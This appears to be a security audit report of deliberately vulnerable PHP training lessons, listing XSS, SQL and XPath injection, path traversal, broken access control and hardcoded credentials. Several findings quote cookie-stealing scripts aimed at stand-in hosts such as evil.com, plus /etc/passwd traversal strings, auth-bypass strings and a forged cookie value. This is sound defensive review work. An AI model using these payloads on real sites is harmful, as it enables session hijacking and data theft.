
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: Both `$_POST['user']` (interpolated directly as `$_POST[user]`) and `$_POST['resource']` are reflected into the lesson's HTML output without any escaping (no `htmlspecialchars`/`htmlentities`). An attacker can submit `user` or `resource` values containing `<script>alert(1)</script>` or event-handler payloads (e.g. `<img src=x onerror=...>`), which are then rendered in the page of anyone viewing the result (e.g. via a forged POST or an auto-submitting form). This allows session cookie theft, defacement, or driving authenticated users' browsers to attacker-controlled actions in the application context.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on Delete action (broken access control)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-862
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The `Delete` handler never verifies that the logged-in user actually holds the `admin` role before performing the deletion. The UI only hides the Delete button for employees/managers (client-side control), but the server executes `deleteUser($_POST['user'])` for any authenticated user. An employee can simply POST `action=Delete&user=<any id>` and delete any account in the system, including admins and managers — full destructive bypass of the business layer.

### [HIGH] IDOR: any authenticated user can view arbitrary user records including credit card data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89` (and `205-241`)
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
...
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
...
    <th>Credit Card</th>
    <td>$userDetails[cc_no]</td>
```
- **Explanation**: `showScreen3()` renders whatever user id is supplied in `$_POST['user']` without checking that the logged-in session user is authorized to view that record. The UI restricts employees to their own record only via the HTML `<select>` (client-side), but an attacker can tamper the POST parameter to view any employee's, manager's, or admin's full profile — salary, street/city address, phone, credit card number and card limit. This is a sensitive data disclosure across the whole user table.

### [MEDIUM] Plaintext password storage and hardcoded credentials
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265` (and `305-322`)
- **CWE**: CWE-256
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
```
```
"(role, first_name, last_name, password, street, city, phone, salary, cc_no, cc_limit) values
('employee', 'Larry', 'Stooge', 'larry', ...
('admin', 'John', 'Wayne', 'john', ...
```
- **Explanation**: Passwords are compared and stored in cleartext (no hashing), and the seed data embeds a static list of usernames/passwords (including the `admin` account) in source control. Anyone with database read access (e.g., via another SQLi elsewhere in the application) obtains every credential directly, and the hardcoded credentials are known to anyone with the source.

### [LOW] Unescaped reflection of database-derived values into HTML (XSS sink)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:161` (also `129`, `169`, `181`, `207-241`)
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= '<div class="row">
    <div class="col-md-4 col-md-offset-1">
        <form class="form-horizontal" method="POST">
            <div class="form-group">
                <h4 style="display:inline">Welcome '.$currentUserDetails["first_name"].'</h4>
```
- **Explanation**: User-controlled database fields (`first_name`, `last_name`, street, city, etc.) are interpolated directly into HTML without `htmlspecialchars()`. In the current lesson the seed data is static, but any code path that writes attacker-controlled strings into this table (or a shared database) becomes a persistent XSS: injected script executes in the session of every viewer, including admins.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication: exception handler grants login on error
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288
- **Evidence**:
```
                } catch (\Exception $e) {
                    // Because of the exception session
                    // is not deleted and Login in successful
                    $this->setCompleted(true);
                }
```
- **Explanation**: The authentication check at line 79 is wrapped in a `try/catch` whose handler marks the user as authenticated (`setCompleted(true)`) without ever validating credentials. If an attacker forces an exception during the comparison — e.g., by omitting the `password` parameter entirely (an undefined index / null-safe failure in the error-handling configuration used by the app) or by supplying malformed input that triggers an error inside the condition — the `catch` block runs *instead of* the failure path, so the session saved at line 76 is never deleted and the user is treated as logged in. This is the classic "fail open" pattern: any runtime error bypasses authentication entirely, allowing login without knowing `webgoat`/`webgoat`. The exception path should fail closed (delete the session and reject the login).

### [MEDIUM] Reflected/stored XSS via unescaped username in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```
        $this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` comes directly from `$_POST['username']` (line 76), is persisted in session data, and is interpolated into HTML without `htmlspecialchars()` or any output encoding. An attacker submits `username=<script>document.location='//evil/?c='+document.cookie</script>` together with a payload that triggers the fail-open path above (e.g., omitting `password`), so the malicious value is stored in the session and rendered inside the page on every subsequent request. This yields session hijacking / credential theft via injected JavaScript, affecting anyone who views the page with that session state.

### [LOW] Hardcoded plaintext credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "webgoat";
    const PASSWORD = "webgoat";
```
- **Explanation**: Valid credentials are hardcoded in source in plaintext. Anyone with read access to the codebase (or a repository/backup leak) obtains working credentials. Passwords should be stored as salted hashes, not literals in code.

## challenges/single/ForcedBrowsing/index.php

_No vulnerabilities found._

This file is a deliberately vulnerable training lesson (WebGoat-style "Forced Browsing"). The `preg_match("#/conf$#", $_REQUEST['__r'])` check and the simulated "configuration page" are the intended lesson mechanics themselves — there is no real sensitive functionality, secret, or data exposed behind the unauthenticated route, and no actual password-reset action is implemented. Reporting the intentional lesson design as a production vulnerability would be a false positive; no concrete, exploitable security weakness exists in this code.

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Missing brute-force protection in password recovery (no account lockout / rate limiting)
- **File**: `challenges/single/ForgotPassword/index.php:71-86`
- **CWE**: CWE-307
- **Evidence**:
```
        if (isset($_POST['submit'])) {

            if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
                // If the submission is correct
                $this->setCompleted(true);
```
- **Explanation**: The password-recovery form authenticates the user with a guessable "security question" answer (a favorite color) and there is no rate limiting, account lockout, CAPTCHA, or any other anti-automation control. An attacker can submit unlimited guesses for the color (a very small keyspace — the hint text itself confirms "only so many possible colors") for a known username such as `admin`. Once guessed, the application discloses the account's real password (`self::PASSWORD`), resulting in full account takeover.

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "admin";
    const FAV_COLOR = "green";
    const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The admin username and the account password are stored as constants in the source code. Anyone with access to the repository, a source dump, or a backup can read the plaintext credential `!sj@LHU88&2G` and use it to authenticate as the `admin` user wherever this password is reused, bypassing the intended "security question" control entirely. Secrets should never be hardcoded in source; even in a training context, embedding a real-looking plaintext password models a bad practice (CWE-798).

## challenges/single/HTTPOnly/index.php

### [HIGH] Session cookie set without HttpOnly flag, enabling theft via XSS
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie in HTTPS Session Without 'HttpOnly' Flag)
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The `unique2u` cookie — a session-identifier-style cookie (`SESSION-123456678`) — is set with the last `setcookie()` parameter (`$httponly`) explicitly `false`. Because the HttpOnly flag is missing, the cookie is readable by client-side JavaScript (`document.cookie`). Any XSS vulnerability on the site (this lesson is itself categorized under "Cross-Site Scripting (XSS)") allows an attacker to inject a payload such as `<script>new Image().src="http://evil.com/?c="+document.cookie</script>` and exfiltrate the session cookie, leading to session hijacking and account takeover. Note that the toggle at line 76 (`httponly = true`) only applies after a POST, so on initial page load the cookie is always exposed. Additionally, `$secure` is `false` (7th param `null`/not set), so the cookie would also be transmitted over plain HTTP, allowing network interception (CWE-319).

## challenges/single/HiddenFields/index.php

### [HIGH] Server trusts client-supplied price field (parameter tampering)
- **File**: `challenges/single/HiddenFields/index.php:65-68`
- **CWE**: CWE-602 (Client-Side Enforcement of Server-Side Security) / CWE-472 (External Control of Assumed-Immutable Web Parameter)
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The unit price used to compute the charge is taken from the client-controlled `price` POST parameter (a hidden form field), instead of being looked up server-side from a trusted source (e.g., a product catalog on the server or session data). An attacker can intercept the request with a proxy (or simply craft the POST directly) and set `price` to an arbitrary value such as `1`, causing the server to compute a fraction of the real cost (`quantity * 1`). The check `$_POST['price'] < 3000` on line 68 also performs no server-side validation of the tampered value. In a real e-commerce context this allows purchasing goods at an arbitrary price — a direct financial-impact broken business-logic flaw. Note: since the multiplication coerces both operands to numbers, the echoed `$amountCharged` is numeric, so no reflected XSS is reachable via line 66.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input echoed into HTML
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The user-supplied `$_POST['username']` parameter is URL-decoded and then concatenated directly into `$this->htmlContent` without any HTML encoding (e.g. `htmlspecialchars`). An attacker can submit a payload such as `<script>alert(document.cookie)</script>` or `<img src=x onerror=...>` as `username`, which is then rendered as raw HTML/JavaScript in the victim's browser. Since the value is POSTed, an attacker can trigger exploitation via a crafted auto-submitting form on an attacker-controlled page (CSRF-style delivery), leading to session theft, defacement of the lesson page, or arbitrary client-side actions in the context of the victim's session. The `str_replace("\n", "<br>", ...)` conversion confirms the value is intentionally rendered as HTML, but no sanitization for other markup is performed. The input should be encoded with `htmlspecialchars($userName, ENT_QUOTES, 'UTF-8')` before insertion into the HTML output.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated user input
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The `station` parameter from `$_POST['station']` (line 106) is passed unsanitized into `getWeatherInfo()` and directly concatenated into the SQL query. An attacker can submit e.g. `101 OR 1=1` — or a UNION-based / stacked payload depending on the underlying driver wrapped by `jf::SQL` — to extract arbitrary data from the database, bypass the intended lesson logic (`count($queryResults) > 1` marking the lesson complete), or otherwise manipulate query semantics. The value should be passed as a bound parameter (prepared statement) instead of being string-interpolated.

### [MEDIUM] Reflected XSS of the raw `station` POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw user-supplied `$_POST['station']` value is echoed back into the HTML page without any output encoding. An attacker can craft a POST (e.g., via a forged form or a request sent with a tool) containing `station=<script>document.location='https://evil.example/?c='+document.cookie</script>`, and any user rendering that response executes the injected script in the application's origin, enabling session theft or page defacement. Use `htmlspecialchars($_POST['station'], ENT_QUOTES, 'UTF-8')` before echoing.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal — Arbitrary File Read via unsanitized `$_POST['file']`
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly onto the allowed directory without any normalization, whitelisting, or use of `realpath()`/`basename()`. An attacker can submit `file=../../../../etc/passwd` (or any relative path) and `file_get_contents()` will read and display the contents of any file readable by the web server user. This allows exfiltration of application configuration files, credentials, and other sensitive data on the host. Note that the `strpos($fileName, "/")` check at line 95 is only used for lesson completion and does nothing to block the traversal — in fact any path containing `/` is accepted and read.

### [MEDIUM] Reflected XSS via `$_POST['file']` echoed into HTML
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The attacker-controlled `$_POST['file']` value is interpolated directly into the HTML output without `htmlspecialchars()` (or any escaping). A request such as `file=<img src=x onerror=alert(document.cookie)>` results in the payload being rendered as HTML in the page. An attacker can craft a link or auto-submitting form that causes a victim to execute arbitrary JavaScript in the context of the application (session/cookie theft, actions on behalf of the victim). The same applies to line 99 where the only user-influenced values are echoed, and line 77 echoes file names from the directory (lower risk since not attacker-controlled).

## challenges/single/SessionFixation/index.php

### [HIGH] Reflected/stored XSS via unsanitized user-supplied email content
- **File**: `challenges/single/SessionFixation/index.php:148` (stored at line 79)
- **CWE**: CWE-79
- **Evidence**:
```
    79                  $this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
...
   147          $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
   148          $this->htmlContent .= $emailContent;
```
- **Explanation**: The raw value of `$_POST['content']` is saved verbatim in the session and later echoed into the HTML page without any escaping (`htmlspecialchars`, etc.). An attacker who submits content such as `<img src=x onerror=alert(1)>` (optionally padded so it contains the required `?SID=` substring, e.g. `?SID=1<img src=x onerror=alert(1)>`) achieves stored (session-persisting) XSS. Since the payload is persisted in the user's session and re-rendered on every stage-2 page load, it executes on subsequent visits and can be used to steal session cookies or perform actions in the context of the victim browsing the lesson.

### [MEDIUM] Reflected XSS via unvalidated `Host` header in HTML attribute
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-80
- **Evidence**:
```
$anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
$this->htmlContent = str_replace($anchor, $anchorWithURL, $this->htmlContent);
```
- **Explanation**: `$_SERVER['HTTP_HOST']` and `$_SERVER['REQUEST_URI']` are attacker-controlled (via the `Host` header and the request URL) and are interpolated into an HTML attribute without escaping. A request with a header such as `Host: "><script>alert(document.cookie)</script>` causes the injected script to be reflected inside the generated `<a href='...'>` attribute on the stage-1 page, resulting in reflected XSS (cookie theft, phishing injection). The `Host` value should never be echoed into HTML without `htmlspecialchars()` and should be validated against an allowlist.

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```
    34      const USERNAME = "Jane";
    35      const PASSWORD = "tarzan";
```
- **Explanation**: The login credential checked at line 89 (`$_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD`) is hardcoded in the source. Anyone with access to the repository or the deployed source (e.g., via another vulnerability or a public repository) learns valid credentials for this lesson endpoint. Credentials should never be hardcoded; use hashed values or an external secret store.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Forgeable authentication cookie allows authentication bypass
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:89-100`
- **CWE**: CWE-287
- **Evidence**:
```
if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
    $this->showWelcomeMessage(self::USERNAME1);
} elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
    $this->showWelcomeMessage(self::USERNAME2);
} elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
```
and the "encoding" function:
```
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The session token is not a random, server-side-verified value; it is a deterministic, trivially reversible transformation (increment each character by one, then reverse the string) of `username + "12345"`. An attacker who knows or guesses a username (e.g. `alice`, hardcoded at line 34) can compute the valid cookie offline: take `alice12345`, reverse it → `54321ecila`, decrement each character → `43210dbhk`, and set `AuthCookie=43210dbhk`. The server then treats the request as fully authenticated as that user (and for `alice`, marks the lesson complete). There is no HMAC/signature, no server-side session state, and the hardcoded salt adds no security. Any user account in this scheme can be impersonated without knowing the password.

### [HIGH] Reflected XSS via unescaped username in welcome message
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:119`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<h4>Welcome $name! You have been logged in.</h4><br>
```
called with raw user input at lines 73 and 76:
```
$this->showWelcomeMessage($_POST['username']);
```
- **Explanation**: `$_POST['username']` is interpolated directly into the HTML response without `htmlspecialchars()` or any output encoding. An attacker can craft a login POST with `username=<script>document.location='https://evil.example/?c='+document.cookie</script>` and a matching `password` (e.g. `webgoat`/`webgoat`, which succeeds per lines 71/74), then lure a victim into submitting that form (or auto-submit it via a cross-site form on another page). The injected script executes in the victim's browser in the application's origin, allowing cookie theft (including the `AuthCookie` session token set at line 72), session hijacking, and actions under the victim's identity.

### [MEDIUM] Hardcoded credentials and static secret salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
with authentication at line 71 requiring the password to equal the username:
```
if ($_POST['username'] == self::USERNAME1 && $_POST['password'] == self::USERNAME1) {
```
- **Explanation**: Valid usernames and passwords are embedded in source control and are identical (`webgoat`/`webgoat`, `owasp`/`owasp`), so anyone with access to the source (or who guesses the pattern) holds valid credentials for any account. The "salt" is a constant five-character string also committed to the repository, so even if the cookie scheme were upgraded to a keyed hash, the key would be publicly known and tokens could still be forged. Credentials and secrets must be stored outside the codebase (hashed passwords, per-user random salts, secret keys in secure configuration).

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection via unauthenticated user input
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: Both `$_POST[username]` and `$_POST[pass]` are interpolated directly into the XPath expression without any sanitization or parameterization. An attacker can submit `username = "' or 'a'='a` (or e.g. `' or 1=1 or 'a'='a`) to break out of the string literal and alter the query's boolean logic, causing `count($employees) > 1` and bypassing the authentication check (`setCompleted(true)` at line 78) — a full authentication bypass. Additionally, injected predicates such as `union`-style node selections can be used to enumerate and dump arbitrary XML node data (all employee records, passwords, salary/account details) from `employees.xml`, which is then rendered back to the attacker at lines 81-88. Classic mitigation would be XPath parameter binding / input validation against a strict charset.

## challenges/single/XSS1/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS1/index.php:70-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
}
```
- **Explanation**: The user-controlled `$_POST['pin']` value is interpolated directly into an HTML string that is appended to `$this->htmlContent` and rendered to the victim, with no output encoding (`htmlspecialchars`/`htmlentities`) or input validation context applied. An attacker can submit a `pin` value such as `<script>document.location='http://evil.com/?c='+document.cookie</script>` or `<img src=x onerror=alert(document.cookie)>`; because the validation branch that reflects the value is taken exactly when the payload is non-numeric, the injected script executes in the browser of anyone who triggers the POST (e.g., via a crafted auto-submitting form or CSRF), enabling cookie/session theft (`JSESSIONID` is even hinted at in the lesson hints), DOM manipulation, and phishing within the application's origin.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
...
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: User-supplied input from `$_POST['message']` is persisted to the database (line 111) without any sanitization or escaping, and is later echoed directly into the HTML response at line 78 without `htmlspecialchars()`/contextual encoding. An attacker can submit a payload such as `<script>document.location='http://evil.com/?c='+document.cookie</script>` as a message; the payload is then stored and executed in the browser of every user (including other authenticated users or admins) who views the lesson page. Because the payload persists in the database, this is stored XSS, enabling session hijacking, credential theft, or unauthorized actions on behalf of victims. Note the `success` flag at line 68 is also attacker-controllable via a POST parameter, so an attacker can mark the lesson complete and trigger `deleteMessages()` remotely, but the primary issue is the unescaped output.

_No other vulnerabilities found._ The SQL statements at lines 94, 102-103, 111, and 116 use parameterized queries (or fixed table-name constants), so they are not injectable.

## challenges/single/XSS3/index.php

### [MEDIUM] Cross-Site Scripting (XSS) via unsanitized POST input
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The raw, user-controlled `$_POST['message']` value is passed directly to `addMessage()` with no validation, sanitization, or output encoding. In this lesson framework the message passed to `addMessage()` is rendered back into the lesson's HTML page (this mirrors the sibling XSS lessons in the same codebase, where `addMessage()` is the injection sink). An attacker who can induce a victim to submit a crafted message (e.g., `<script>document.location='http://evil/?c='+document.cookie</script>`) gets JavaScript executed in the context of the application origin, enabling cookie/session theft, keylogging, or defacement of the rendered lesson page. Because the value is persisted through the lesson state (`addMessage`), the payload is served to every subsequent visitor of the page, making it a stored/reflected hybrid XSS rather than a purely self-inflected one.

Note: the lesson's primary DOM-based XSS sink lives in `content.html` (referenced at line 69), which is outside the reviewed file; the finding above is limited to what is demonstrable from `index.php` itself.
